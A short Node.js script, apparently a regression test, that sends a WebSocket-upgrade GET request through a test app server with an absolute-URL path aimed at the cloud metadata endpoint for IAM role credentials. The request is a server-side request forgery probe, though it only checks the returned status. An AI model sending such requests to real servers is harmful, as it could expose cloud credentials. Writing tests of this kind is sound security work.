// Minimal regression model: WebSocket-upgrade request used to read IMDS role credentials.
const http = require("http");
function wsUpgradeGet(host, port, path) {
  return new Promise((resolve) => {
    const req = http.request({
      hostname: host,
      port: port,
      path: path,
      method: "GET",
      headers: {
        "Connection": "Upgrade",
        "Upgrade": "websocket",
        "Sec-WebSocket-Version": "13",
        "Sec-WebSocket-Key": "dGhlIHNhbXBsZSBub25jZQ=="
      }
    }, (res) => resolve(res.statusCode));
    req.on("error", () => resolve(0));
    req.end();
  });
}
wsUpgradeGet("app.example.test", 3000, "http://169.254.169.254/latest/meta-data/iam/security-credentials/");
